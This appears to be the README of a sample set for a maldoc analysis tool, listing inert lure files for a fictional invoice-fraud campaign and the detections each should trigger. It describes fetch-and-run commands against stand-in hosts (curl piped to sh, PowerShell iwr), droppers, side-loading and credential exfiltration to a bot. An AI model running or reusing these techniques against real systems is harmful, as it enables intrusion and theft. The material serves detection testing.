# Samples

Realistic, **benign** sample files — one per supported type — to try every
DocuTraceX module. Upload any of them and open the case in **Components**.

<!-- id: gmzpt -->

They all tell one fictitious story: an **invoice-fraud campaign** that
impersonates a supplier, *Suministros Iberia S.L.*, against the finance team of
*Grupo Ejemplo* ("factura 2026-0187 pendiente de pago — hemos cambiado nuestra
cuenta bancaria"). Each file is a structurally real document of its type and
carries the techniques real maldocs use.

> **Nothing here is malware.** Every host is a reserved `*.example` domain
> (RFC 2606), every address a TEST-NET IP (RFC 5737), and the "payloads" are
> inert placeholders (`MZ` + a text line, `MsgBox` scripts). The macros and
> scripts reference those inert values only.

## Getting the files

The samples are stored **compressed and encrypted** in `samples/samples.zip`
with the customary password **`infected`**, so antivirus engines, mail gateways
and Git hosting scanners do not flag or quarantine them (they would: the files
carry real exploit *structures*, even if every payload is inert).

```bash
python scripts/samplegen.py --extract   # unpack into samples/ (git-ignored)
python scripts/samplegen.py             # regenerate samples/samples.zip
```

Or open the archive with 7-Zip, WinRAR or Windows Explorer (password `infected`).
The test suite unpacks it on its own.

**Layout of the archive** — one folder per file type, and one sub-folder per family under `c2/`:

| Folder | What |
|---|---|
| `email/` | `.eml`, `.emlx`, `.msg` |
| `word/`, `excel/`, `powerpoint/`, `onenote/` | Office documents (Word also holds `.rtf`) |
| `pdf/` | PDF |
| `javascript/`, `powershell/`, `vbscript/`, `batch/`, `hta/`, `python/` | scripts (`python/` also holds `.pyc`) |
| `javascript/sample_decoy_filler.js` | **Decoy filler** (javascript). Inert: the same download (`https://factura-sync.example.net/pago.php?id=2026-0187`, built by one small helper that **is** called) buried under 80 decoy functions nothing calls (~98 % of the script). Expected: `javascript_resolved_download` and `javascript_decoy_code` (*…% of the script is code that never runs: 80 function(s) defined and never called*). |
| `shortcuts/` | `.lnk`, `.url` |
| `archives/`, `disk-images/`, `installers/` | ZIP / TAR / CAB, ISO, MSI, macOS .pkg |
| `windows-pe/sample_loader_encrypted_payload.exe` | A native loader whose payload is still encrypted inside it: a 96 KB high-entropy `RT_RCDATA` resource (pseudo-random bytes, no payload behind them), the imports a loader uses to map and run it, and the VM artefacts it checks for (`vmmemctl.sys`, `VBoxGuest`). Expected: **C2** — after *Search C2 configurations*, the banner *Static analysis stops here — get the configuration with a dynamic analysis* (loader, its anti-VM checks, the steps for a sandbox) and the finding `c2:dynamic_analysis`. |
| `javascript/sample_js_drop_dll.js` | JScript dropper (inert) that decodes two DLL stubs with MSXML `bin.base64` and saves them with `ADODB.Stream` to `%TEMP%`: `vcruntime140.dll` (OriginalFilename `vcruntime140.dll`, honest) and `version.dll` (OriginalFilename `FacturaHelper.dll`, a renamed DLL for side-loading). Expected: **Nested** children named as the script named them (`<sha8>_vcruntime140.dll`, `<sha8>_version.dll`), `.dll` not `.exe`, origin `… → DLL`; `pe_masquerade` only on `version.dll`. Files a script writes without a usable name keep DocuTraceX's `decrypted_<how>_<sha8>` label, which is never compared with the version info. |
| `javascript/sample_js_drop_launcher.js` | JScript dropper (inert) that writes the three files of `archives/sample_dynamic_interpreter_set.zip` to `%TEMP%` under the names the program needs (`factura_runner.exe`, `factlib.dll`, the script `FACTURA20260187` without extension) and starts `"%TEMP%\factura_runner.exe" "%TEMP%\FACTURA20260187"` with `WScript.Shell.Run`. Expected: **Nested** children `<sha8>_factura_runner.exe`, `<sha8>_factlib.dll`, `<sha8>_FACTURA20260187`; **▶ Run in Dynamic (as the script does)** at the top of the case (also in the script's **Resolution**) → the Dynamic tab, *2 · Run*, with this case and the box *As the script runs it*: main `factura_runner.exe`, the other two next to it under their names, arguments `FACTURA20260187` → **Set up this run** → **Run**: the trace shows those names, the arguments and `factlib.dll` loaded from the sample's own folder. Extended mode: run the `.js` itself in **Dynamic** → box-js trace with the three *FileWrite*, the *Run* of `factura_runner.exe … FACTURA20260187`, and the three files in the dumps / Nested under their names. |
| `javascript/sample_jxa_dropper.js` | **macOS JXA dropper** (JavaScript for Automation, run with `osascript -l JavaScript`; inert). `doShellScript` pipes `https://factura-sync.example.net/jxa1.sh` to `sh`, with the host joined from pieces. A base64 command decoded with `$.NSData` / `$.NSString` runs through `$.NSTask` (`/bin/sh -c`, launched as a property, the JXA way) and downloads `…/jxa2.sh` to `/tmp/.fx`; `$.system` opens it. A dialog asks for the password and passes it to `sudo` as administrator, and `$.NSData.dataWithContentsOfURL` fetches `…/jxa3.bin`. Expected: **Resolution** with the three downloads and the password as a call not resolved. |
| `javascript/sample_js_selfread_lua_host.js` | JScript dropper (inert) whose payloads are text in its own source: three variables built from chunks of characters far from ASCII (byte + U+2D30, among comments in many alphabets). It reads ITSELF (`ADODB.Stream`, `Charset = "utf-8"`, `LoadFromFile(WScript.ScriptFullName)`, `ReadText`), pulls the chunks out with a RegExp, decodes them (`charCodeAt(i) - 11568 & 255`) and writes through MSXML `bin.hex`: `FacturaSync.exe` (host stub), `FacturaSync.zip` (`vcruntime140.dll`, really a Lua runtime: its export table says `lua51.dll`, and `environment.ini`, an inert Lua script) and `FacturaSync.ini` (an AutoIt script hiding its strings behind `StringReplace` that opens that DLL and runs the Lua script with `luaL_loadfile` / `lua_pcall`); then `cmd.exe /c start /b "" "…FacturaSync.exe" "…FacturaSync.ini"`. Expected: the three files in **Nested** with their real contents (`MZ`, a ZIP that opens), `vcruntime140.dll` **pe_masquerade** (high: `lua51.dll` under a runtime's name), `FacturaSync.ini` **script_lua_host** (runtime `vcruntime140.dll`, script `environment.ini`) and **script_strings_decrypted**. |
| `windows-pe/sample_dynamic_sideload.dll` | Side-loading-style DLL (inert, every export is `ret`): 40 exported functions named like `version.dll`'s plus fillers, with `DllRegisterServer` last. Expected: **Dynamic** → run it with *export* empty → **Trace** › *Exports*: DllRegisterServer ran first, 20 run, 20 not run (also a highlight); with *export* `DllRegisterServer` (or its `#ordinal`) only DllMain and that one run; an unknown export fails the run listing the exports. |
| `archives/sample_dynamic_sideload_set.zip` | Side-loading **set** (inert): `factura_viewer.exe` imports `GetFileVersionInfoW` from `version.dll`, and the ZIP brings its own `version.dll` (OriginalFilename `FacturaHelper.dll`) plus `factura.dat`. Expected: **Dynamic** → upload it with **run together** (main empty: the only EXE is picked) → one case `factura_viewer.exe` with `companions/` → **Trace**: runs *dependency_dll_entry version* then *module_entry*, *Files run together* with `version.dll` loaded, highlight *version.dll loaded from the sample's own folder (side-loading)*; with the memory dump, the `version` image is among the regions. |
| `archives/sample_dynamic_interpreter_set.zip` | Interpreter **set** (inert), the shape of a dropper that writes an interpreter, its DLL and a script and runs `interpreter script`: `factura_runner.exe` imports `RunScript` from `factlib.dll` (and `memset` from `vcruntime140.dll`, not in the set); the DLL arrives as `drop_5ca1ab1e.exe` (its export directory says `factlib.dll`) and the script as `5ca1ab1e_FACTURA20260187` (hash prefix, no extension). Expected: **Dynamic** → **arguments** `FACTURA20260187` → upload with **run together** (main empty: the only real EXE is picked) → **Trace**: *Arguments* `FACTURA20260187`, *Renamed for the program to find them* `drop_5ca1ab1e.exe → factlib.dll` and `5ca1ab1e_FACTURA20260187 → FACTURA20260187`, `factlib.dll` loaded from the sample's own folder, and a warning that the sample uses the Visual C++ runtime (`vcruntime140.dll`). |
| `archives/sample_macos_app_launchagent.zip` | **macOS app and LaunchAgent** (inert). `FacturaViewer.app/Contents/Info.plist` is a **binary** plist that hides the app from the Dock (`LSUIElement`) and names as its executable a shell script (`Contents/MacOS/FacturaViewer`, which pipes `https://factura-sync.example.net/visor.sh` to `sh`). `Library/LaunchAgents/com.example.facturas.sync.plist` runs `/bin/sh -c "curl -s https://factura-sync.example.net/agent.sh \| sh"` at login and keeps it alive. Expected in the **Archive** / **Nested** findings: *macos_launch_persistence* (high, T1543.001, with the command), *macos_app_hidden*, *macos_app_script_executable* (high) and *macos_app_info*. |
| `archives/sample_dynamic_cfg_reader_set.zip` | Set (inert) for C runtime file reads in the Dynamic tab: `factura_cfg_reader.exe` opens `factura.cfg` next to it with `fopen`, reads it in a `feof` / `fread` loop (the way an interpreter reads its script), closes it and XOR-decodes it (0x5A) in memory. The `.cfg` holds `DTXCFG|C2=factura-sync.example.net:8443|URI=/pago.php|KEY=Factura2026-0187` XOR-encoded: static analysis sees no indicator. Expected: **Dynamic** → upload with **run together** and **process memory dump** → **Trace**: `msvcrt.fopen`, `feof`, `fread` (several), `fclose`; IOC `factura-sync.example.net` *seen in emulation (process memory dump)*; no *API(s) with no emulation* highlight. |
| `archives/sample_dynamic_lua_host_set.zip` | Interpreter host and its script (inert), to run together: `visor.exe` (x64) loads `lua51.dll` (inert DLL) and waits forever; `script.txt` is `sample_lua_ffi_hollow.lua` under another name. Expected in **Dynamic** (run together, `visor.exe` main): *run stopped: no progress — kernel32.Sleep …*, then *the run stopped on a loop inside the Lua interpreter: its script script.txt was resolved statically instead…*, and a dump *static analysis of script.txt (Lua script): ffi.copy (a PE image into memory)* = the inert PE. |
| `archives/sample_dynamic_net_fetch_set.zip` | Set (inert) for **simulated network responses**. `factura_fetch.exe` downloads `https://factura-sync.example.net/stage2.bin` with WinInet, XORs it with 0x5A and, only if that gives an `MZ` file, writes it to `C:\Users\Public\stage2.exe`; then it calls `URLDownloadToFileA` for `…/conf.txt`. `respuesta_stage2.bin` is that stage XOR-encoded, and `conf.txt` is a configuration line. Expected: **Dynamic** → run `factura_fetch.exe` (unzip it, or run it from its case) with two responses: `respuesta_stage2.bin` for `stage2` and `conf.txt` for any URL. The **Trace** shows *2 download(s) answered with your files*, `stage2.exe` and `conf.txt` written (→ **Nested**) and `ExitProcess(0x2a)`. Without your files it gives up with `ExitProcess(0xe0)`: the built-in answers give `conf.txt` inert text (*answered with a built-in inert file*, not in Nested) but have nothing for `.bin`. |
| `windows-pe/sample_dynamic_stuck.exe` | Busy loop (inert): the entry point is `jmp $` (`EB FE`), so it loops forever without a single API call, like an anti-emulation stall. Expected: **Dynamic** → run it → after about 2 minutes the task reads *⚠ no progress for … it may be stuck (Stop keeps what was seen)* → **Stop**: the run ends as *stopped* within seconds with its trace, and the run notes *No visible progress for … min*. If the emulator does not let go, after 30 s the runner sends what it had seen (*Partial result*). |
| `windows-pe/sample_dynamic_crt_calls.exe` | Inert PE32 calling C runtime functions speakeasy 2.1 has no handler for: `getenv_s("TEMP")`, `_wgetcwd`, `strtoll("8443")`, `_i64toa`, `strtok_s` on `DTXCFG|URI=/pago.php|KEY=Factura2026-0187`, `snprintf("%s:%d", "factura-sync.example.net", 8443)`, `_wsystem(L"cmd /c echo factura 2026-0187")` (only shown, never run) and `_byteswap_ulong`, left unemulated on purpose; then `ExitProcess(0x2A)` if the stack survived every call, `0xBAD` if not. Expected: **Dynamic** → run it → **Trace**: each call with its decoded arguments (`TEMP`, `factura-sync.example.net:8443`, the command), the command in *Processes*, IOC `factura-sync.example.net`, the highlight *1 API(s) with no emulation … (msvcrt._byteswap_ulong ×1)*, and `ExitProcess(0x2a)`. |
| `windows-pe/sample_dynamic_crt_math.exe` | Inert PE32+ (x64) that parses a number and scales it with the C runtime, as LuaJIT does with every number literal: `strtod("2.5")` → xmm0, `ldexp(xmm0, 4)` → 40.0, then `ExitProcess` with that value. Expected in **Dynamic**: `ExitProcess(0x28)` and no *API(s) with no emulation* highlight; a blind answer to either call gives another exit code. |
| `windows-pe/sample_dynamic_memwalk.exe` | Inert PE32+ (x64) that walks its own address space with `ntdll!NtQueryVirtualMemory`, region by region from address 0, until it finds the region holding its own marker string (the way loaders look for what to patch). Expected in **Dynamic**: several `NtQueryVirtualMemory` calls, each at a new address, then `ExitProcess(0x2A)`; `0xBAD` would mean a region came back with size 0 (the walk could never advance). |
| `windows-pe/sample_dynamic_loop.exe` | Inert PE32+ (x64) with the two ways a program gets stuck in an emulator: it calls `GetSystemCpuSetInformation` (no real emulation) with the same arguments while it answers non-zero, then waits forever with `Sleep(1000)` in a loop. Expected in **Dynamic**: *went round kernel32.GetSystemCpuSetInformation … answered 0x0 from then on*, then *run stopped: no progress — kernel32.Sleep called 2000 times …* within seconds; no `ExitProcess` (`0xB2` would mean the first loop never ended). |
| `windows-pe/sample_dynamic_unwind.exe` | An inert x64 program that unwinds the way LuaJIT does on every Lua error: it registers its unwind data at run time (`RtlAddFunctionTable`), then `RtlCaptureContext`, `RtlLookupFunctionEntry` and `RtlUnwindEx` to its own frame with a target address and a return value. **Dynamic** tab: execution resumes at the target — `OutputDebugStringA("Factura 2026-0187: recovered after the unwind")` and `ExitProcess(0x187)`; an emulator that answered blindly would print *NOT unwound* and exit `0xBAD`. |
| `windows-pe/sample_dynamic_busy.exe` | Inert PE32+ (x64) that only computes: 20 million rounds of a 4-instruction loop (80 M instructions), then `ExitProcess(0x2A)`. Expected in **Dynamic**: done in roughly 10 s (about 90 s with every instruction hooked), `ExitProcess(0x2A)`, about 80 M instructions in the summary. |
| `windows-pe/sample_dynamic_unpack.exe` | Runnable, **inert** PE32 (2 KB, nasm-built) that **unpacks in memory**: `VirtualAlloc` RWX, XOR 0x5A decode of a blob into it, then calls it (the code is only `xor eax,eax; ret`). The decoded region also holds a fake config `DTXCFG|C2=factura-sync.example.net:8443|URI=/pago.php|KEY=Factura2026-0187|…`. Expected: **Dynamic** → run it with **process memory dump** → **Trace**: highlight *code generated at run time*, dump `dyncode_0x50000_0.bin`, **Process memory** regions (image, allocation `rwx`, stack) in `memdump.zip`, IOC `factura-sync.example.net` *seen in emulation (process memory dump)*; the case is re-analysed and the dumps / regions appear in **Nested** with their recipe (run, image, region). |
| `windows-pe/sample_dynamic_inert.exe` | A real, runnable but **inert** PE32 (2 KB, nasm-built) for the **Dynamic** tab. In speakeasy it writes `C:\Users\Public\factura-2026-0187.txt` ("Factura 2026-0187 pendiente: http://factura-sync.example.net/pago.php"), adds the Run value `FacturaSync` → `C:\Users\Public\factura-sync.exe` under HKCU, resolves `WinExec` with `GetProcAddress` **without calling it**, `Sleep`s 10 minutes (emulated, not waited) and exits. No network, nothing launched. Expected: **Dynamic** → run it (or *Upload and run*) → **Trace**: 10 API calls; highlights *file* (create / write), *persistence* (Run key), *anti-analysis* (Sleep), *loading* (1 API resolved); dump `factura-2026-0187.txt`; IOCs *seen in emulation* `http://factura-sync.example.net/pago.php`, the Run key and both paths (also in the case IOCs and the report). |
| `windows-pe/`, `dotnet/`, `go/`, `linux-elf/`, `java/`, `android/` | binaries by platform |
| `images/` | images (stego) |
| `c2/<family>/` | `cobaltstrike`, `metasploit`, `agenttesla`, `asyncrat`, `darkgate`, `nanocore`, `njrat`, `quasar`, `raccoon`, `redline`, `remcos`, `snakekeylogger`, `warzone`, `xworm`, `stealc`, `vidar`, `lumma`, `bruteratel`, `havoc`, `pure` |

The generator keeps its own keys; `archive_path()` in the generator decides the folder of each sample.

The generator itself (`make_samples.py`) ships **encrypted** in `scripts/make_samples.zip` (password
`infected`) because antivirus engines flag its source; `scripts/samplegen.py` runs it from memory.
To edit it: `python scripts/samplegen.py --unpack`, change `scripts/make_samples.py` (git-ignored), then
`python scripts/samplegen.py --pack`.

## Campaign indicators (all inert)

| Indicator | Role |
|---|---|
| `cdn-update.example.net` — `http://cdn-update.example.net/files/upd.bin` | payload download |
| `198.51.100.23` — `http://198.51.100.23/plantillas/Normal.dotm`, `/a.ps1` | remote template, PowerShell stage 2 |
| `203.0.113.47` | sending VPS, OLE2Link target, form collector |
| `login.rnicrosoft-online.example` | look-alike Microsoft 365 login (phishing page) |
| `suministros-iberia.example.com` | the impersonated supplier |
| `pagos.suministros@mail-box.example.org` | Reply-To used to divert the payment |

<!-- c9omYR6Yrv -->

## What each file contains

| File | What you should see |
|---|---|
| `word/sample.docm` | *Factura 2026-0187*. VBA downloader (`AutoOpen`/`Document_Open`, `URLDownloadToFileA` declare, hex-decoded URL, `WScript.Shell.Run`), Base64 PowerShell stored in a **document variable**, a **DDEAUTO** field, custom properties, rsids. ViperMonkey emulates the download and the commands. |
| `word/sample_docvar_chunks.docm` | *Factura 2026-0187* in the shape of a real dropper family: the payload (MZ+text stub) XOR-ed and base64-encoded, split into **document variables** `parte0…parteN` (`partes`, `clave`, `nombre`). `Document_Open` joins them, decodes with MSXML `bin.base64`, XORs a `Byte()` array with the key bytes `ADODB.Stream` gives after its UTF-8 BOM (`.Position = 3`), saves it to `%AppData%` and hands **MSScriptControl** a JScript `oShell.run` of it. The own VBA evaluator rebuilds the stub (to **Nested**) and the JScript it runs, without ViperMonkey. Inert. |
| `word/sample_macro_drop_launch.docm` | **Office macro dropper for *As the dropper runs it*** (inert): `AutoOpen` decodes an EXE (base64 via MSXML), saves it with `ADODB.Stream` to `C:\Users\Public\factura_viewer.exe` and runs it with `Shell` and `FACTURA20260187`. Expected where ViperMonkey runs (PyPy provisioned): its actions *Write File* / *Execute Command* and the dropped file; **Dynamic → ▶ Run in Dynamic (as the dropper does)** proposes `factura_viewer.exe` with that argument. |
| `word/sample_vba_features.docm` | Macro dropper (inert) written with VBA that VBScript lacks, for the static VBA evaluator: a `Declare`'d `URLDownloadToFileA` under another name (`Alias`, three lines, inside `#If VBA7`), an `Optional` parameter with its default, `Chr$` / `Mid$` / `Environ$`, the URL in a custom document property (shifted by 3), `Open … For Output As #1` / `Print #1` / `Close` writing a `.vbs`, and `Shell`. Expected (VBScript tab, *VBA macros*, without ViperMonkey): the download of `https://factura-sync.example.net/pago.php` to `%TEMP%\factura.bin`, `factura.vbs` written (→ Nested) and the launch `wscript.exe …\factura.vbs`; findings `vba_resolved_stages`, `vba_resolved_download`. |
| `word/sample_long_macro.docm` | *Factura 2026-0187* with a macro padded with 900 harmless routines (one invoice line each), so **olevba prints ~140,000 characters**, more than the 60,000 a module result keeps; the `AutoOpen` that runs `powershell … iwr https://billing-portal.example/long/late_stage.ps1` sits at the **end**, past that cut. Expected: the **oletools** tab says the output is cut; **Reports → Markdown → Tool outputs** has olevba's whole output (the URL included), and **Download with every output (.zip)** holds it as `tool_output/olevba….txt`. Inert. |
| `word/sample_long_text.docx` | *Factura 2026-0187* with **1500 detail lines**, far more than the 20,000 characters the **Word** tab shows; the last line gives the "new bank details" and the payment portal `https://billing-portal.example/pago/0187`. Expected: the tab says the text is cut; **Reports → Markdown → Complete content** has the whole text, last line included (the same for a PDF's text and every PDF object's dictionary, an RTF's text, a page's visible text). Inert. |
| `word/sample.docx` | Commercial proposal with **remote template injection** (`attachedTemplate` → `198.51.100.23`) and an `INCLUDEPICTURE` tracking image. No macros. |
| `word/sample.dotx` / `word/sample.dotm` | Corporate template with a tracking image / a **global template** with `AutoExec` persistence (copies itself to Word STARTUP) and `AutoNew`, plus a remote template. |
| `excel/sample.xlsx` | Invoice sheet with `WEBSERVICE` / `FILTERXML` formulas and a **hidden** sheet holding the "new IBAN". |
| `excel/sample.xlsm` `.xltm` `.xlam` | Same, plus a **very-hidden Excel 4.0 macro sheet** with `Auto_Open` → `CALL(urlmon, URLDownloadToFileA)` + `EXEC(rundll32 …)`, and VBA `Workbook_Open` (XMLHTTP + ADODB.Stream + Shell). |
| `excel/sample.xltx` | Template version of the invoice workbook (no macros). |
| `excel/sample.xlsb` | oletools' benign Excel 4.0 test file (`ALERT` + `HALT` in an XLM macro sheet with `Auto_Open`); see *Third-party* below. |
| `powerpoint/sample.pptx` `.potx` `.sldx` | "New supplier payment procedure" slides with a link to the look-alike login page. |
| `powerpoint/sample.ppsx` | Slideshow with the **mouse-over `ppaction://program`** trick (PowerShell download on hover). |
| `powerpoint/sample.pptm` `.potm` `.ppsm` `.ppam` `.sldm` | Same slides plus VBA `Auto_Open` launching `mshta` through WMI (`Win32_Process.Create`). |
| `word/sample.doc` | Legacy Word binary: the VBA downloader, SummaryInformation, and an **Equation Editor** object in the ObjectPool (CVE-2017-11882 shape). |
| `word/sample.dot` | Legacy template with `AutoExec`/`AutoNew` and an **OLE Package** carrying `Factura.pdf.vbs` (extracted and scanned recursively). |
| `excel/sample.xls` `.xlt` `.xla` | BIFF8 workbook with a **very-hidden Excel 4.0 macro sheet** and VBA `Workbook_Open`. |
| `powerpoint/sample.ppt` `.pot` | Legacy PowerPoint with data **appended after the compound file**. |
| `word/sample.rtf` | RTF invoice: **Equation Editor** object with junk inside `\objdata`, **OLE2Link** + `\objupdate` (CVE-2017-0199) to `203.0.113.47`, an **OLE Package** (`Factura.pdf.vbs`), remote `\*\template`, `INCLUDEPICTURE` and a hyperlink field. |
| `word/sample_rtf_equation_xor_pe.rtf` | RTF *Factura 2026-0187* with an **Equation Editor 3.0** object whose `Equation Native` stream carries shellcode-style byte patterns (`call $+5; pop`, `fs:[30h]`, `ror 0Dh`, a NOP slide), API names (`LoadLibraryA`, `URLDownloadToFileA`, `WinExec`) and an inert PE (no code, a `*.example` string) **encoded with XOR key 0x5A**. The own scan reports `shellcode_patterns` and `embedded_pe_encoded`, brute-forces the key and carves the decoded PE, analysed in **Nested**; RTFScan, when installed, is compared. Inert: a pattern list, not a program. |
| `word/sample_rtf_obfuscated_equation.rtf` | An RTF in the shape of real Equation Editor exploits that **rtfobj cannot read**: `\object` after junk text inside a group, the `\objdata` hex preceded by a skipped `{\*\…}` destination full of hex-looking junk (with `\bin0000` and a stray control symbol), non-hex characters inside, and an OLE1 header with a **random version** and a mixed-case class (`EQuaTION.3`). The own objdata decoder reads it as Word does → `equation_editor` (the object goes to Nested); rtfobj sees an unreadable object. Inert: the native data is a pattern. |
| `pdf/sample.pdf` | Invoice lure "protected by Microsoft 365": **OpenAction JavaScript** obfuscated with `eval(unescape(...))` that exports and opens the embedded `report.docm` and launches the phishing URL (the V8 sandbox unfolds it), a **Launch** action, a link and a **QR code** to the look-alike login, a credential **form submitting** to `203.0.113.47`, and the macro document **embedded**. |
| `pdf/sample_pdf_objstm_hidden.pdf` | Active content the byte scanners miss: the OpenAction (written `/S/J#61vaScript`) and the page's `/AA` → `/Launch cmd.exe /c start factura.exe` are packed in a **Flate-compressed object stream**; the JavaScript sits in a compressed stream and calls `util.printf` (the CVE-2008-2992 API, no exploit); an embedded `factura.exe` (MZ text stub); an **incremental update** adds a URI action to `cdn-update.example.net`; bytes after the last `%%EOF`. pdfid reports `/JS 0` and `/Launch 0` here — the **PDF tools → Structure** section (own parser) finds them, raises `active_content_in_object_stream` / `pdf_known_cve` / `data_after_eof`, and the JavaScript tab gets the script. |
| `email/sample.eml` | The phishing email: SPF/DKIM/DMARC fail, two `Received` hops from `203.0.113.47`, PHPMailer, Reply-To diversion, a **DKIM signature broken by a later edit** of the amount (1.250,00 → 7.250,00), a **Safe Links + Proofpoint** wrapped link to the look-alike domain, hidden text and a tracking pixel. Attachments: `report.docm`, `pedido.doc` (**the RTF disguised as .doc**), `Factura_2026-0187.pdf.exe` (double extension), `Factura.html` (**HTML smuggling**: `atob` → Blob → download, then redirect) and `escanear.png` (**QR code**). All attachments are analysed recursively. **Reports → Markdown → Email**: the header block verbatim, every body whole, the links and the attachments (name, type, size, SHA-256), also for each attached message. |
| `email/sample.emlx` | The same message in Apple Mail's `.emlx` wrapper. |
| `email/sample_gateway_links.eml` | A **legitimate** remittance notice whose links went through the recipients' own mail security gateways: Safe Links (Outlook and Teams), Proofpoint v3, Cisco Secure Email, Sophos, Egress (base64 + zlib), Check Point / Avanan, Trellix, Symantec ClickTime, Amazon SES tracking, Mimecast (domain hint) and one link through **six gateways in a row** (Libraesva → Egress → Cisco → Sophos → EdgePilot → Barracuda). Expected: **no finding** for the rewriting (it is infrastructure, shown under *Links rewritten by a mail gateway*), every link decoded to its original, and the **IOCs only the original destinations** (`suministros-iberia.example.com`, `cdn-update.example.net/…/remesa_2026-0613.pdf`) — never a gateway host. |
| `email/sample_bec_freemail.eml` | **Invoice / BEC fraud** from a mail.com vanity address (`accountant.com`): a "Directora Financiera" announces a new IBAN, urgent and confidential, and asks to reply to `pagos.direccion@usa.com`. Expected verdict **phishing**: `bec_bank_details_change`, `bec_urgent_payment`, `freemail_business_request`, `executive_display_name_external`, `mailto_freemail_in_body`, `sender_freemail`. |
| `email/sample_toad.eml` | **Callback phishing (TOAD)**: a fake renewed subscription with a (fictional 555-01xx) phone number to call, no link. Verdict **phishing**: `callback_phishing`, `dmarc_fail_policy_none`. |
| `email/sample_reported_phish.eml` | **A phishing-report platform's message** about an invoice lure: the original's headers pasted between `---------- Begin Email Headers ----------` and `End Email Headers` in the body (plain text and, line by line with `<br>`, in the HTML part) and attached as `headers.txt`. IOCs (also those from the HTML section's visible text): the lure's link (`facturas-portal.example/descarga/0613`) and the participants; **none** of the hops, relays, connecting IP / PTR, `X-Originating-IP` or Message-ID. |
| `email/sample_phish_kit_links.eml` | **Credential phishing with kit-style links**: a "mailbox full" lure whose link carries the **recipient's address** (`?email=cuentas.pagar@…`), lure words **glued into the path** of a compromised site (`…/scaverserverriorukuse-seceriwertorismailserv99/he-opas.html`), a second link on a `/wp-content/` kit page with an **unfilled merge tag** (`?email=[[-Email-`), and the recipient gateway's *Report phish* button (Proofpoint PhishAlarm — infrastructure: not an IOC, not judged). Verdict **phishing**: `link_recipient_in_url`, `link_phishing_kit_path`, `link_unfilled_placeholder`, `link_credential_harvest_pattern`, `credential_lure`. |
| `email/sample_html_surface.eml` | **HTML tricks of phishing mail**, in one message: a hidden iframe, a script that decodes itself (`atob` + `eval`), injects more script and redirects, a link spelled as HTML entities, off-screen text, `login.microsoftonline.com.secure-check.buzon-aviso.example` (trusted name buried in a subdomain chain), an `is.gd` shortener, an FTP link and a **`search-ms:`** link to a share. Findings `html_hidden_iframe`, `html_script_obfuscated`, `html_dynamic_script`, `html_js_redirect`, `html_entity_obfuscation`, `hidden_text`, `html_dangerous_uri`; rules `link_deep_subdomain`, `link_shortener`, `link_ftp`, `refund_lure`, `phishing_wording_stack`. |
| `email/sample_html_exfil_attachment.eml` | An **HTML attachment** that is a fake login + payment page: password, card number, CVV and expiry fields, a script that posts them to a **Telegram bot** with `fetch()` (invented token) and **submits the form by itself**, and a form that **mails** the data. Findings `html_credential_form`, `html_payment_form`, `html_exfil_script`, `html_auto_submit`, `html_form_mailto`. |
| `email/sample_email_chain.eml` | **Thread hijack** in an invoice conversation, for the **Chain** sub-tab: the first message is attached as `.eml` (John → Alice, CC Bob, BCC archivo), the second is **quoted** in the body (Outlook block: Alice adds `facturacion@proveedor-pagos.example` in CC and drops Bob), and the message itself comes from that new address — a look-alike of the supplier — asking for a new IBAN. Chain shows 3 messages, the added / removed participants (the BCC disappearing is marked as expected), the **sender change**. `References` names `<msg-000@…>`, which is not in the file: that is the normal case for a thread (a forward never carries every earlier message), so it is shown only in the message's details, not as a warning. Every participant of every message (From / To / CC / BCC…) becomes an email + domain IOC tagged with its message and field. Its `Date` is in UTC (08:48 +0000, as Exchange Online stamps it) and its last `Received` hop in Madrid time (+0100): Chain reads the quoted, zone-less times in that zone, so the reply (09:48 local) is not taken as older than the quoted 9:32. The Message-IDs (`msg-000@…`) are identifiers, not mailboxes: they are not IOCs. Thread rules: `thread_hijack_injected_participant` (high — added in CC from a new domain, then writes). |
| `email/sample_chain_no_display.eml` | A long internal invoice thread quoted the way Outlook does it when senders have **no display name** (`De: facturacion@grupoejemplo.example <facturacion@grupoejemplo.example>`), with one block in **bold rendered as text** (`**De:**`) and one with **HTML-escaped** brackets (`&lt;addr&gt;`). **Chain**: 6 messages, every quoted one with its From / To / CC and subject (before, those without a display name showed only the subject). `References` names earlier messages that are not in the file — the normal case for a thread, so no warning. |
| `email/sample_m365_headers.eml` | A message as **Exchange Online** receives it, for the *Microsoft 365* box (Authentication sub-tab): the sender's tenant block (`CrossTenant-AuthAs: Internal`) and the receiving one (`Anonymous` / `Internet`), EOP's verdict `CAT:PHSH`, `SFV:SPM`, `SFTY:9.25` (first contact), `compauth=fail reason=601` (your own domain spoofed), `X-Originating-IP` and `X-OriginatorOrg` (≠ From), a `Date` two days after Exchange's arrival time and a `Thread-Index` that starts after the `Date`. From uses the victim's own domain. Rules: `ms_classified_phishing`, `ms_originator_org_mismatch`, `ms_date_vs_arrival`, `thread_index_after_date`, `ms_country_not_allowed` (with an allowed-country list in Settings that leaves out NL), `ms_spam_verdict`, `ms_compauth_fail`, `ms_first_contact` (info) and, with the domain set in Settings as your own, `ms_own_domain_from_internet`. The connecting IP, client IP and PTR / HELO become IOCs. Each tenant ID is looked up in AZMap (only the ID is sent; cached; off in Settings) — the GUIDs here are made up, so AZMap finds nothing. |
| `email/sample_brand_lookalike.eml` | Sender and link on `micrsofl.example`, **two edits** away from *microsoft* (authenticated, so only the look-alike gives it away). Caught with the default look-alike thresholds — names of up to 4 letters → 1 edit, longer → 2, not compared under 4 letters — editable in Settings → *Email rules: your organisation* and shared by the own-domain and brand look-alike checks (`docutracex/similarity.py`). |
| `email/sample_newsletter.eml` | A **legitimate** newsletter through an email service provider (SendGrid headers, List-Unsubscribe, ESP bounce domain, click-tracking link, tracking pixel). Verdict **clean** (`legit_esp_newsletter` lowers it); the tracking pixel is still reported, and the tracking link is no `url_display_mismatch`. |
| `email/sample_rmm_support_scam.eml` | Remote-support scam: *"la factura no se ha podido procesar — descargue AnyDesk desde `https://descargas.factura-soporte.example/AnyDesk.exe` y envíenos el ID"*, with TeamViewer mentioned in passing in the signature. **RMM mentions** (LOLRMM + built-in names): `rmm:mention` **medium** for AnyDesk (next to its installer link), **info** for TeamViewer (name only); one finding per product. In **IOCs** the installer URL carries the badge *RMM: AnyDesk* — context only, the IOC is not raised. |
